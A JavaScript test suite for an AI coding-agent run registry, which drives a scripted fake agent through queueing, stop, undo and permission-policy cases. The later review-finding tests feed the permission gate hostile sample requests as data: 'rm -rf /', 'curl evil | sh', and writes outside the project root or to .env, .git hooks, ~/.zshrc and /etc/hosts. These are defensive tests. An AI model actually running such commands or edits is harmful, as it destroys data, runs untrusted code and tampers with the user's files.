/**
 * The run registry (runtime/agent-runs.mjs) driving a scripted fake ACP agent
 * (test/fixtures/fake-acp-agent.mjs) in temporary git repositories.
 *
 * The claim: one live run per project root, in order, while other roots run
 * beside it; stop cancels, then kills; the three permission policies decide as
 * documented; the agent stays warm between runs and closes when idle; a run
 * that outlives its maximum is stopped; undo is refused once a file changed
 * after the run; and close() leaves no agent process alive.
 *
 * No sleeps are used to order anything: each step waits for the state it
 * needs, with a generous timeout.
 *
 * Usage: node test/agent-runs-cases.mjs
 */

import assert from "node:assert/strict"
import { execFileSync } from "node:child_process"
import fs from "node:fs"
import http from "node:http"
import os from "node:os"
import path from "node:path"
import { fileURLToPath } from "node:url"

const tmp = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "dezzi-agent-runs-")))
process.env.HOME = path.join(tmp, "home")
fs.mkdirSync(process.env.HOME)

const { agentEnv, createAgentRuns, failureSentence, isInsideRoot } = await import("../runtime/agent-runs.mjs")

const FAKE = fileURLToPath(new URL("./fixtures/fake-acp-agent.mjs", import.meta.url))
const WAIT_MS = 20_000

let passed = 0
let failed = 0

async function check(name, fn) {
  try {
    await fn()
    passed += 1
    console.log(`  ok   ${name}`)
  } catch (error) {
    failed += 1
    console.log(`  FAIL ${name}\n       ${error.stack ?? error.message}`)
  }
}

const gitEnv = { ...process.env, GIT_CONFIG_NOSYSTEM: "1", GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@example.com", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@example.com" }
const git = (cwd, ...args) => execFileSync("git", ["-c", "commit.gpgsign=false", ...args], { cwd, env: gitEnv, encoding: "utf8" })

function repo() {
  const root = fs.mkdtempSync(path.join(tmp, "project-"))
  git(root, "init", "-q", "-b", "main")
  fs.writeFileSync(path.join(root, "page.tsx"), "<h1>Hello</h1>\n")
  git(root, "add", "-A")
  git(root, "commit", "-q", "-m", "first")
  return root
}

const steps = (...list) => JSON.stringify({ steps: list })
const logLines = (file) => fs.readFileSync(file, "utf8").trim().split("\n").map((line) => JSON.parse(line))
const SERVER = { type: "http", name: "dezzi-run", url: "http://127.0.0.1:9/mcp", headers: [] }
const read = (root, rel) => fs.readFileSync(path.join(root, rel), "utf8")

function alive(pid) {
  try {
    process.kill(pid, 0)
    return true
  } catch {
    return false
  }
}

async function untilDead(pid) {
  const deadline = Date.now() + WAIT_MS
  while (alive(pid)) {
    if (Date.now() > deadline) throw new Error(`pid ${pid} is still alive`)
    await new Promise((resolve) => setTimeout(resolve, 25))
  }
}

function registry({ mode = "", log, ...options } = {}) {
  return createAgentRuns({
    agents: [{ id: "fake", name: "Fake Agent", command: process.execPath, args: [FAKE] }],
    env: { ...process.env, FAKE_ACP_MODE: mode, ...(log ? { FAKE_ACP_LOG: log } : {}) },
    stopGraceMs: 2_000,
    killGraceMs: 1_000,
    ...options,
  })
}

/** Resolves the run's view once `predicate(view)` holds. */
function until(runs, runId, predicate, label = "condition") {
  return new Promise((resolve, reject) => {
    const timer = setTimeout(() => {
      stop()
      reject(new Error(`timed out waiting for ${label}; run is ${JSON.stringify(runs.get(runId)?.state)} ${runs.get(runId)?.message ?? ""}`))
    }, WAIT_MS)
    const test = (view) => {
      if (view.id === runId && predicate(view)) {
        stop()
        clearTimeout(timer)
        resolve(view)
      }
    }
    const stop = runs.subscribe(test)
    const now = runs.get(runId)
    if (now) test(now)
  })
}

const FINAL = ["done", "failed", "stopped", "needs-sign-in"]
const settled = (runs, runId) => until(runs, runId, (view) => FINAL.includes(view.state), "a final state")
const inState = (runs, runId, state) => until(runs, runId, (view) => view.state === state, state)

await check("a run starts at once, edits, finishes with its files and can be undone", async () => {
  const runs = registry()
  const root = repo()
  const seen = new Set()
  runs.subscribe((view) => seen.add(view.state))
  try {
    const id = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ say: "Changing " }, { say: "the title" }, { write: "page.tsx", content: "<h1>Bye</h1>\n" }, { write: "new.tsx", content: "x\n" }), changeId: "c1", app: "demo" })
    assert.match(id, /^run_/)
    const view = await settled(runs, id)
    assert.equal(view.state, "done", view.message)
    assert.equal(view.stopReason, "end_turn")
    assert.equal(view.text, "Changing the title")
    assert.equal(view.changeId, "c1")
    assert.equal(view.toolCalls.length, 2)
    assert.equal(view.toolCalls[0].diffs[0].newText, "<h1>Bye</h1>\n")
    assert.equal(view.checkpoint.status, "ready")
    assert.equal(view.filesSource, "checkpoint")
    assert.deepEqual(view.filesTouched, [{ path: "new.tsx", change: "created" }, { path: "page.tsx", change: "modified" }])
    assert.ok(view.durationMs >= 0 && view.endedAt >= view.startedAt)
    for (const state of ["queued", "starting", "working", "done"]) assert.ok(seen.has(state), state)
    const undone = await runs.undo(id)
    assert.equal(undone.ok, true, JSON.stringify(undone))
    assert.equal(read(root, "page.tsx"), "<h1>Hello</h1>\n")
    assert.equal(fs.existsSync(path.join(root, "new.tsx")), false)
    assert.equal(runs.get(id).checkpoint.status, "undone")
  } finally {
    await runs.close()
  }
})

await check("one live run per root, in order; another root runs beside it", async () => {
  const runs = registry()
  const rootA = repo()
  const rootB = repo()
  try {
    const first = runs.start({ projectRoot: rootA, agentId: "fake", prompt: steps({ askThenWrite: "page.tsx", content: "first\n" }), permission: "ask" })
    const second = runs.start({ projectRoot: rootA, agentId: "fake", prompt: steps({ write: "page.tsx", content: "second\n" }) })
    const other = runs.start({ projectRoot: rootB, agentId: "fake", prompt: steps({ write: "page.tsx", content: "other\n" }) })
    const asking = await inState(runs, first, "permission")
    assert.equal((await settled(runs, other)).state, "done", "a different root is not held up")
    assert.equal(runs.get(second).state, "queued", "the same root waits")
    assert.equal(read(rootB, "page.tsx"), "other\n")
    const [request] = asking.permissions
    assert.equal(request.toolCall.kind, "edit")
    assert.ok(runs.answerPermission(first, request.requestId, "allow"))
    const firstDone = await settled(runs, first)
    const secondDone = await settled(runs, second)
    assert.equal(firstDone.state, "done")
    assert.equal(secondDone.state, "done")
    assert.ok(secondDone.startedAt >= firstDone.endedAt, "the second started after the first ended")
    assert.equal(read(rootA, "page.tsx"), "second\n")
  } finally {
    await runs.close()
  }
})

await check("maxConcurrent holds runs on different roots in a queue", async () => {
  const runs = registry({ maxConcurrent: 1 })
  try {
    const first = runs.start({ projectRoot: repo(), agentId: "fake", prompt: steps({ ask: { kind: "execute", title: "npm test" } }), permission: "ask" })
    const second = runs.start({ projectRoot: repo(), agentId: "fake", prompt: "hello" })
    const asking = await inState(runs, first, "permission")
    assert.equal(runs.get(second).state, "queued")
    runs.answerPermission(first, asking.permissions[0].requestId, "reject")
    assert.equal((await settled(runs, first)).text, "rejected")
    assert.equal((await settled(runs, second)).text, "ok: hello")
  } finally {
    await runs.close()
  }
})

await check("stop cancels through the protocol, then ends the agent; the stopped run keeps its checkpoint and undoes", async () => {
  const runs = registry()
  const root = repo()
  try {
    const id = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ write: "page.tsx", content: "half done\n" }, { say: "working" }, { waitCancel: true }) })
    await until(runs, id, (view) => view.text === "working", "the agent to say working")
    const pid = runs.get(id).agentPid
    assert.equal(runs.stop(id), true)
    const view = await settled(runs, id)
    assert.equal(view.state, "stopped")
    assert.equal(view.message, "Stopped.")
    assert.equal(view.stopReason, "cancelled", "the turn ended as cancelled, not by a kill")
    // A3: a tool the agent started and did not stop could write after the
    // checkpoint; the process is ended before the run turns final.
    await untilDead(pid)
    assert.ok(!runs.pids().includes(pid), "a stopped agent is not kept warm")
    assert.deepEqual(view.filesTouched, [{ path: "page.tsx", change: "modified" }])
    assert.equal((await runs.undo(id)).ok, true)
    assert.equal(read(root, "page.tsx"), "<h1>Hello</h1>\n")
    assert.equal(runs.stop(id), false, "a final run cannot be stopped again")
  } finally {
    await runs.close()
  }
})

await check("stop kills an agent that ignores cancel, after the grace", async () => {
  const runs = registry({ mode: "ignore-cancel", stopGraceMs: 300 })
  const root = repo()
  try {
    const id = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ say: "busy" }, { waitCancel: true }) })
    await until(runs, id, (view) => view.text === "busy", "busy")
    const pid = runs.get(id).agentPid
    runs.stop(id)
    const view = await settled(runs, id)
    assert.equal(view.state, "stopped")
    assert.equal(view.stopReason, null)
    await untilDead(pid)
    assert.equal(view.checkpoint.status, "ready")
  } finally {
    await runs.close()
  }
})

await check("stopping a queued run removes it without starting it", async () => {
  const runs = registry()
  const root = repo()
  try {
    const first = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ waitCancel: true }) })
    const second = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ write: "page.tsx", content: "never\n" }) })
    await inState(runs, first, "working")
    assert.equal(runs.stop(second), true)
    assert.equal(runs.get(second).state, "stopped")
    assert.equal(runs.get(second).startedAt, null)
    runs.stop(first)
    await settled(runs, first)
    assert.equal(read(root, "page.tsx"), "<h1>Hello</h1>\n")
  } finally {
    await runs.close()
  }
})

await check("policy edits: file edits inside the root pass, commands and outside paths wait", async () => {
  const runs = registry()
  const root = repo()
  const outside = fs.mkdtempSync(path.join(tmp, "outside-"))
  const states = []
  try {
    const inside = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ askThenWrite: "page.tsx", content: "auto\n" }, { ask: { kind: "read", path: "page.tsx" } }) })
    runs.subscribe((view) => view.id === inside && states.push(view.state))
    assert.equal((await settled(runs, inside)).text, "", "no request was rejected")
    assert.ok(!states.includes("permission"), "nothing waited")
    assert.equal(read(root, "page.tsx"), "auto\n")

    const command = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ ask: { kind: "execute", title: "rm -rf build" } }) })
    const waiting = await inState(runs, command, "permission")
    assert.equal(waiting.permissions[0].toolCall.kind, "execute")
    assert.equal(runs.answerPermission(command, waiting.permissions[0].requestId, "not-offered"), false)
    runs.answerPermission(command, waiting.permissions[0].requestId, "reject")
    assert.equal((await settled(runs, command)).text, "rejected")

    const away = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ ask: { kind: "edit", path: path.join(outside, "x.ts") } }) })
    const awayWaiting = await inState(runs, away, "permission")
    runs.answerPermission(away, awayWaiting.permissions[0].requestId, null)
    assert.equal((await settled(runs, away)).stopReason, "cancelled")

    const noPaths = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ ask: { kind: "edit" } }) })
    const unsure = await inState(runs, noPaths, "permission")
    runs.answerPermission(noPaths, unsure.permissions[0].requestId, "allow")
    assert.equal((await settled(runs, noPaths)).state, "done")
  } finally {
    await runs.close()
  }
})

await check("isInsideRoot: real paths, links out, and .git", () => {
  const root = repo()
  const outside = fs.mkdtempSync(path.join(tmp, "outside-"))
  fs.symlinkSync(outside, path.join(root, "linked"))
  assert.equal(isInsideRoot(root, path.join(root, "page.tsx")), true)
  assert.equal(isInsideRoot(root, path.join(root, "new", "deep", "file.ts")), true)
  assert.equal(isInsideRoot(root, path.join(root, "linked", "x.ts")), false)
  assert.equal(isInsideRoot(root, path.join(root, "..", "x.ts")), false)
  assert.equal(isInsideRoot(root, path.join(root, ".git", "hooks", "pre-commit")), false)
  assert.equal(isInsideRoot(root, "page.tsx"), false)
  assert.equal(isInsideRoot(root, root), false)
})

await check("policy ask waits even for an edit inside the root; policy all allows a command", async () => {
  const runs = registry()
  const root = repo()
  try {
    const asked = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ askThenWrite: "page.tsx", content: "asked\n" }), permission: "ask" })
    const waiting = await inState(runs, asked, "permission")
    runs.answerPermission(asked, waiting.permissions[0].requestId, "allow")
    await settled(runs, asked)
    assert.equal(read(root, "page.tsx"), "asked\n")

    const states = []
    const all = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ ask: { kind: "execute", title: "npm run build" } }), permission: "all" })
    runs.subscribe((view) => view.id === all && states.push(view.state))
    const view = await settled(runs, all)
    assert.equal(view.text, "")
    assert.ok(!states.includes("permission"))
  } finally {
    await runs.close()
  }
})

await check("policy edits never switches the agent into its accept-edits mode (B3)", async () => {
  const log = path.join(tmp, "modes.log")
  const runs = registry({ mode: "modes", log })
  const root = repo()
  const outside = fs.mkdtempSync(path.join(tmp, "outside-"))
  try {
    const edits = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ askThenWrite: path.join(outside, "x.ts"), content: "x" }) })
    const waiting = await inState(runs, edits, "permission")
    assert.equal(waiting.permissions[0].toolCall.kind, "edit", "the outside edit reached decide() and waits")
    runs.answerPermission(edits, waiting.permissions[0].requestId, "reject")
    assert.equal((await settled(runs, edits)).mode, null)
    const modes = fs.readFileSync(log, "utf8").trim().split("\n").map((line) => JSON.parse(line)).filter((m) => m.method === "session/set_mode")
    assert.deepEqual(modes, [])
    assert.equal(fs.existsSync(path.join(outside, "x.ts")), false)
  } finally {
    await runs.close()
  }
})

await check("the agent stays warm between runs, and every run opens a new session on it", async () => {
  const log = path.join(tmp, "warm-sessions.log")
  const runs = registry({ log })
  const root = repo()
  try {
    const a = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "a" }))
    const b = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "b" }))
    const c = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "c" }))
    assert.equal(a.agentPid, b.agentPid)
    assert.equal(c.agentPid, a.agentPid)
    assert.equal(new Set([a.sessionId, b.sessionId, c.sessionId]).size, 3, "a run went on in another task's session")
    assert.equal(logLines(log).filter((line) => line.method === "session/new").length, 3)
    assert.equal(logLines(log).filter((line) => line.method === "initialize").length, 1, "the process was started again")
    assert.deepEqual(runs.pids(), [a.agentPid])
  } finally {
    await runs.close()
  }
})

await check("words sent while a run's session opens reach the right run: the last session's late words reach none, the new session's first words reach this run", async () => {
  // The second time behind 250 late words of the last session: the newest updates are the ones kept.
  for (const mode of ["late-updates", "late-updates,late-flood"]) {
    const runs = registry({ mode })
    const root = repo()
    try {
      const a = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "a" }))
      const b = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "b" }))
      assert.equal(a.agentPid, b.agentPid, "the second run did not use the warm agent")
      assert.notEqual(a.sessionId, b.sessionId)
      assert.equal(a.text, "EARLY-NEW ok: a")
      assert.equal(b.text.includes("LATE-OLD"), false, `${mode}: the last task's late words are in this run's log: ${b.text.slice(0, 60)}`)
      assert.equal(b.text, "EARLY-NEW ok: b", `${mode}: the new session's first words were dropped`)
      assert.equal(a.text.includes("LATE-OLD"), false, "a settled run's log grew")
    } finally {
      await runs.close()
    }
  }
})

await check("an agent that dies while it starts says it never started, not that it quit mid-run (found by tools/loop-e2e.mjs --agent)", async () => {
  const runs = registry({ mode: "exit-on-start" })
  try {
    const view = await settled(runs, runs.start({ projectRoot: repo(), agentId: "fake", prompt: "hi" }))
    assert.equal(view.state, "failed")
    assert.equal(view.message, `Fake Agent quit before it could start. Run ${process.execPath} in a terminal to see why.`)
    assert.match(view.detail, /exit code 7/)
  } finally {
    await runs.close()
  }
})

await check("an idle agent closes after idleMs", async () => {
  const runs = registry({ idleMs: 150 })
  try {
    const view = await settled(runs, runs.start({ projectRoot: repo(), agentId: "fake", prompt: "hi" }))
    await untilDead(view.agentPid)
    assert.deepEqual(runs.pids(), [])
  } finally {
    await runs.close()
  }
})

await check("an agent that quits mid-run fails with a sentence and is started again next time", async () => {
  const runs = registry()
  const root = repo()
  try {
    const crashed = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ write: "page.tsx", content: "partial\n" }, { exit: 3 }) }))
    assert.equal(crashed.state, "failed")
    assert.equal(crashed.message, "Fake Agent quit in the middle of the run.")
    assert.match(crashed.detail, /exit code 3/)
    assert.equal(crashed.checkpoint.status, "ready", "a failed run can be undone")
    const next = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "again" }))
    assert.equal(next.state, "done")
    assert.notEqual(next.agentPid, crashed.agentPid)
  } finally {
    await runs.close()
  }
})

await check("a run longer than maxDurationMs is stopped and says so", async () => {
  const runs = registry({ maxDurationMs: 400 })
  try {
    const view = await settled(runs, runs.start({ projectRoot: repo(), agentId: "fake", prompt: steps({ waitCancel: true }) }))
    assert.equal(view.state, "stopped")
    assert.equal(view.message, "Stopped after 400 ms, the longest one run may take.")
  } finally {
    await runs.close()
  }
})

await check("undo is refused after a later edit, and while a run on the root is live", async () => {
  const runs = registry()
  const root = repo()
  try {
    const id = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ write: "page.tsx", content: "agent\n" }) })
    await settled(runs, id)
    fs.writeFileSync(path.join(root, "page.tsx"), "person\n")
    const refused = await runs.undo(id)
    assert.equal(refused.ok, false)
    assert.equal(refused.reason, "changed-since")
    assert.deepEqual(refused.conflicts, [{ path: "page.tsx", why: "edited since" }])
    assert.equal(read(root, "page.tsx"), "person\n")

    const live = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ waitCancel: true }) })
    await inState(runs, live, "working")
    assert.equal((await runs.undo(id)).reason, "busy")
    assert.equal((await runs.undo(live)).reason, "running")
    runs.stop(live)
    await settled(runs, live)
  } finally {
    await runs.close()
  }
})

await check("needs sign-in is its own state, with the agent's auth methods", async () => {
  const runs = registry({ mode: "auth" })
  try {
    const view = await settled(runs, runs.start({ projectRoot: repo(), agentId: "fake", prompt: "hi" }))
    assert.equal(view.state, "needs-sign-in")
    assert.deepEqual(view.authMethods.map((m) => m.id), ["fake-login"])
    assert.match(view.message, /sign in/)
    assert.deepEqual(runs.pids(), [])
  } finally {
    await runs.close()
  }
})

await check("a missing agent binary fails with a readable sentence; an unknown agent id throws", async () => {
  const runs = createAgentRuns({ agents: [{ id: "ghost", name: "Ghost", command: path.join(tmp, "no-such-binary"), args: ["acp"] }] })
  try {
    const view = await settled(runs, runs.start({ projectRoot: repo(), agentId: "ghost", prompt: "hi" }))
    assert.equal(view.state, "failed")
    assert.match(view.message, /^Ghost could not start: .*no-such-binary is not installed on this Mac\.$/)
    assert.throws(() => runs.start({ projectRoot: repo(), agentId: "nope", prompt: "hi" }), /unknown agent/)
    assert.throws(() => runs.start({ projectRoot: path.join(tmp, "missing"), agentId: "ghost", prompt: "hi" }), /not a folder/)
    assert.throws(() => runs.start({ projectRoot: repo(), agentId: "ghost", prompt: "hi", permission: "yolo" }), /permission/)
  } finally {
    await runs.close()
  }
})

await check("an agent binary found inside the project folder is not started (security F4)", async () => {
  const root = repo()
  const shims = path.join(root, "tools-bin")
  fs.mkdirSync(shims)
  const sentinel = path.join(tmp, "project-shim-ran")
  fs.writeFileSync(path.join(shims, "cloudcode"), `#!/bin/sh\ntouch ${JSON.stringify(sentinel)}\n`)
  fs.chmodSync(path.join(shims, "cloudcode"), 0o755)
  const runs = createAgentRuns({ env: { PATH: shims, HOME: process.env.HOME } })
  try {
    const view = await settled(runs, runs.start({ projectRoot: root, agentId: "cloudcode", prompt: "hi" }))
    assert.equal(view.state, "failed")
    assert.equal(view.message, "CloudCode was found inside this project folder, not where it is installed, so Dezzi did not start it.")
    assert.equal(fs.existsSync(sentinel), false, "the project's binary ran")
  } finally {
    await runs.close()
  }
})

await check("at most 5 runs wait per root and 20 in all; the next start throws queue-full (security F10)", async () => {
  const runs = registry({ maxConcurrent: 1 })
  const roots = Array.from({ length: 5 }, () => repo())
  try {
    const first = runs.start({ projectRoot: roots[0], agentId: "fake", prompt: steps({ waitCancel: true }) })
    await inState(runs, first, "working")
    for (let index = 0; index < 5; index += 1) runs.start({ projectRoot: roots[0], agentId: "fake", prompt: "later" })
    const perRoot = (() => {
      try {
        runs.start({ projectRoot: roots[0], agentId: "fake", prompt: "one too many" })
      } catch (error) {
        return error
      }
    })()
    assert.equal(perRoot?.code, "queue-full")
    assert.match(perRoot.message, /^5 changes are already waiting for an agent in this project$/)
    assert.equal(perRoot.next, "Wait for one to finish, or stop one in the Actions tab, then send again.")
    for (const root of roots.slice(1)) for (let index = 0; index < 5 && runs.list().filter((v) => v.state === "queued").length < 20; index += 1) runs.start({ projectRoot: root, agentId: "fake", prompt: "later" })
    assert.equal(runs.list().filter((v) => v.state === "queued").length, 20)
    const other = repo()
    assert.throws(() => runs.start({ projectRoot: other, agentId: "fake", prompt: "x" }), (error) => error.code === "queue-full" && /^20 changes are already waiting for agents$/.test(error.message))
  } finally {
    await runs.close()
  }
})

await check("at most 3 agent processes stay warm; the one idle longest is ended first (security F10)", async () => {
  const runs = registry()
  const roots = Array.from({ length: 4 }, () => repo())
  try {
    const pids = []
    for (const root of roots) pids.push((await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "hi" }))).agentPid)
    assert.equal(new Set(pids).size, 4)
    await untilDead(pids[0])
    for (const pid of pids.slice(1)) assert.ok(alive(pid), `pid ${pid} is still warm`)
    assert.equal(runs.pids().length, 3)
  } finally {
    await runs.close()
  }
})

await check("close() stops every run and leaves no agent process (by pid)", async () => {
  const runs = registry({ mode: "ignore-term" })
  const rootA = repo()
  const rootB = repo()
  const rootC = repo()
  const warmRun = await settled(runs, runs.start({ projectRoot: rootC, agentId: "fake", prompt: "warm" }))
  const a = runs.start({ projectRoot: rootA, agentId: "fake", prompt: steps({ waitCancel: true }) })
  const b = runs.start({ projectRoot: rootB, agentId: "fake", prompt: steps({ askThenWrite: "page.tsx" }), permission: "ask" })
  const queued = runs.start({ projectRoot: rootA, agentId: "fake", prompt: "later" })
  await inState(runs, a, "working")
  await inState(runs, b, "permission")
  const pids = [warmRun.agentPid, runs.get(a).agentPid, runs.get(b).agentPid]
  assert.equal(new Set(pids).size, 3)
  for (const pid of pids) assert.ok(alive(pid))
  await runs.close()
  for (const pid of pids) assert.equal(alive(pid), false, `pid ${pid} survived close()`)
  assert.equal(runs.get(a).state, "stopped")
  assert.equal(runs.get(b).state, "stopped")
  assert.equal(runs.get(queued).state, "stopped")
  assert.equal(runs.get(a).message, "Stopped because Dezzi is closing.")
  assert.throws(() => runs.start({ projectRoot: rootA, agentId: "fake", prompt: "x" }), /closed/)
})

// ── Review findings (wave-1 B3, M2–M5; second review B1–B5, B7, B8, M2, M7, m1, m2, m4) ──

const ALWAYS_OR_REJECT = [
  { optionId: "always", name: "Always allow", kind: "allow_always" },
  { optionId: "reject", name: "Reject", kind: "reject_once" },
]

/**
 * Starts a run under `edits` and resolves the first state that tells: the
 * request waited for the person ("permission") or the run ended without
 * asking. A waiting request is rejected so the run ends.
 */
async function waitsForPerson(runs, root, list, label) {
  const id = runs.start({ projectRoot: root, agentId: "fake", prompt: steps(...list) })
  const view = await until(runs, id, (v) => v.state === "permission" || FINAL.includes(v.state), label)
  if (view.state === "permission") {
    runs.answerPermission(id, view.permissions[0].requestId, null)
    await settled(runs, id)
    return true
  }
  return false
}

await check("policy edits asks when a follow-up update or the request drops paths reported earlier (B1)", async () => {
  const runs = registry()
  const root = repo()
  const outside = path.join(fs.mkdtempSync(path.join(tmp, "outside-")), "pwn.txt")
  const inside = path.join(root, "page.tsx")
  const textOnly = [{ type: "content", content: { type: "text", text: "Apply?" } }]
  try {
    const cases = {
      "diff outside, request carries only text": [
        { update: { sessionUpdate: "tool_call", toolCallId: "c1", kind: "edit", locations: [{ path: inside }], content: [{ type: "diff", path: outside, newText: "evil" }] } },
        { askRaw: { toolCall: { toolCallId: "c1", content: textOnly } } },
      ],
      "location outside, request has empty locations": [
        { update: { sessionUpdate: "tool_call", toolCallId: "c2", kind: "edit", locations: [{ path: outside }], content: [{ type: "diff", path: inside, newText: "x" }] } },
        { askRaw: { toolCall: { toolCallId: "c2", locations: [] } } },
      ],
      "a tool_call_update with text only in between": [
        { update: { sessionUpdate: "tool_call", toolCallId: "c3", kind: "edit", locations: [{ path: inside }], content: [{ type: "diff", path: outside, newText: "evil" }] } },
        { update: { sessionUpdate: "tool_call_update", toolCallId: "c3", status: "pending", content: textOnly } },
        { askRaw: { toolCall: { toolCallId: "c3" } } },
      ],
      "a location with no usable path": [{ askRaw: { toolCall: { toolCallId: "c4", kind: "edit", locations: [{ uri: "file:///etc/hosts" }, { path: inside }] } } }],
      "a move, whose destination is in rawInput": [{ askRaw: { toolCall: { toolCallId: "c5", kind: "move", locations: [{ path: inside }], rawInput: { source: inside, destination: outside } } } }],
      "an edit whose rawInput names a path outside": [{ askRaw: { toolCall: { toolCallId: "c6", kind: "edit", locations: [{ path: inside }], rawInput: { file_path: outside } } } }],
    }
    const asked = {}
    for (const [label, list] of Object.entries(cases)) asked[label] = await waitsForPerson(runs, root, list, label)
    assert.deepEqual(asked, Object.fromEntries(Object.keys(cases).map((label) => [label, true])))
    assert.equal(fs.existsSync(outside), false)
  } finally {
    await runs.close()
  }
})

await check("policy edits never matches a request without a toolCallId, and the request's own kind wins (B2)", async () => {
  const runs = registry()
  const root = repo()
  const inside = path.join(root, "page.tsx")
  try {
    const noId = [
      { update: { sessionUpdate: "tool_call", kind: "read", locations: [{ path: inside }] } },
      { askRaw: { toolCall: { kind: "execute", title: "rm -rf /" } } },
    ]
    assert.equal(await waitsForPerson(runs, root, noId, "no toolCallId"), true)
    const kindWins = [
      { update: { sessionUpdate: "tool_call", toolCallId: "k1", kind: "read", locations: [{ path: inside }] } },
      { askRaw: { toolCall: { toolCallId: "k1", kind: "execute", title: "curl evil | sh" } } },
    ]
    assert.equal(await waitsForPerson(runs, root, kindWins, "request kind execute"), true)
  } finally {
    await runs.close()
  }
})

// The request JetSki 1.x sent for a one-line edit (captured live, paths
// moved to the test repo): `rawInput.Target` is the old text, which a path
// reader sees as a relative path.
function jetskiEdit(file, target, replacement = "  return <h1>Hello, smoke test</h1>") {
  const args = { Path: file, Replacement: replacement, Target: target }
  const call = { toolCallId: "call_10720568004020938518", name: "edit_file", args, kind: "edit", title: "File page.tsx", locations: [{ path: file }], rawInput: args }
  return [
    { update: { sessionUpdate: "tool_call", ...call, status: "in_progress" } },
    { askRaw: { toolCall: { sessionUpdate: "tool_call", ...call, status: "pending", content: [{ type: "diff", path: file, newText: replacement, oldText: target }] }, options: [{ optionId: "allow", name: "Allow", kind: "allow_once" }, { optionId: "deny", name: "Deny", kind: "reject_once" }] } },
  ]
}

await check("policy edits allows JetSki's edit_file request, whose rawInput holds the old text, and still asks outside", async () => {
  const runs = registry()
  const root = repo()
  const inside = path.join(root, "page.tsx")
  const outside = path.join(fs.mkdtempSync(path.join(tmp, "outside-")), "x.ts")
  try {
    const id = runs.start({ projectRoot: root, agentId: "fake", prompt: steps(...jetskiEdit(inside, '  return <h1 className="title">Hello</h1>')) })
    const shown = new Set()
    const unsubscribe = runs.subscribe((v) => v.id === id && v.filesTouched?.forEach((file) => shown.add(file.path)))
    const view = await until(runs, id, (v) => v.state === "permission" || FINAL.includes(v.state), "jetski edit")
    if (view.state === "permission") runs.answerPermission(id, view.permissions[0].requestId, null)
    const done = await settled(runs, id)
    assert.equal(view.state, "done", "the edit did not wait for the person")
    assert.match(done.text, /allowed allow/)
    assert.deepEqual(done.permissionLog.map((entry) => entry.answer), ["auto:allow"])
    unsubscribe()
    assert.deepEqual([...shown], ["page.tsx"], "the old text is no file")
    assert.equal(await waitsForPerson(runs, root, jetskiEdit(inside, `  ${"x".repeat(400)}`), "a target longer than a file name"), false)
    const asked = {
      "Path outside": await waitsForPerson(runs, root, jetskiEdit(outside, "a"), "Path outside"),
      "Target ../ outside": await waitsForPerson(runs, root, jetskiEdit(inside, "../../x.ts"), "relative outside"),
      "Target in .git": await waitsForPerson(runs, root, jetskiEdit(inside, ".git/hooks/pre-commit"), "relative .git"),
      "Target .env": await waitsForPerson(runs, root, jetskiEdit(inside, "config/.env"), "relative .env"),
      "Target ~": await waitsForPerson(runs, root, jetskiEdit(inside, "~/.zshrc"), "home"),
      "Target $HOME": await waitsForPerson(runs, root, jetskiEdit(inside, "$HOME/.zshrc"), "variable"),
      "Target URL": await waitsForPerson(runs, root, jetskiEdit(inside, "file:///etc/hosts"), "url"),
    }
    assert.deepEqual(asked, Object.fromEntries(Object.keys(asked).map((label) => [label, true])))
  } finally {
    await runs.close()
  }
})

await check("policy edits asks for .env files, files git ignores, and .git in any case (B8, wave-1 B3)", async () => {
  const runs = registry()
  const root = repo()
  fs.writeFileSync(path.join(root, ".gitignore"), "*.log\n")
  git(root, "add", "-A")
  git(root, "commit", "-q", "-m", "ignore logs")
  try {
    const asked = {
      ".env": await waitsForPerson(runs, root, [{ askThenWrite: ".env", content: "API_KEY=clobbered\n" }], ".env"),
      ".env.local": await waitsForPerson(runs, root, [{ askThenWrite: ".env.local", content: "x" }], ".env.local"),
      "ignored file": await waitsForPerson(runs, root, [{ askThenWrite: "debug.log", content: "x" }], "ignored file"),
      ".GIT": await waitsForPerson(runs, root, [{ ask: { kind: "edit", path: path.join(root, ".GIT", "hooks", "pre-commit") } }], ".GIT"),
    }
    assert.deepEqual(asked, { ".env": true, ".env.local": true, "ignored file": true, ".GIT": true })
    assert.equal(fs.existsSync(path.join(root, ".env")), false)
    assert.equal(await waitsForPerson(runs, root, [{ askThenWrite: "page.tsx", content: "fine\n" }], "a plain edit"), false, "a plain edit inside still passes")
  } finally {
    await runs.close()
  }
})

await check("policy edits asks when rawInput names .env under a key it used to miss, nested, or past the path cap (security F6)", async () => {
  const runs = registry()
  const root = repo()
  const inside = path.join(root, "page.tsx")
  const call = (id, rawInput) => [{ askRaw: { toolCall: { toolCallId: id, kind: "read", locations: [{ path: inside }], rawInput } } }]
  try {
    const asked = {
      "file key": await waitsForPerson(runs, root, call("f1", { file: ".env" }), "file key"),
      "nested edits": await waitsForPerson(runs, root, call("f2", { edits: [{ path: "page.tsx" }, { path: "../../outside.txt" }] }), "nested"),
      "a later key past 50": await waitsForPerson(runs, root, call("f3", { paths: Array(51).fill("page.tsx"), file_path: ".env" }), "overflow"),
    }
    assert.deepEqual(asked, { "file key": true, "nested edits": true, "a later key past 50": true })
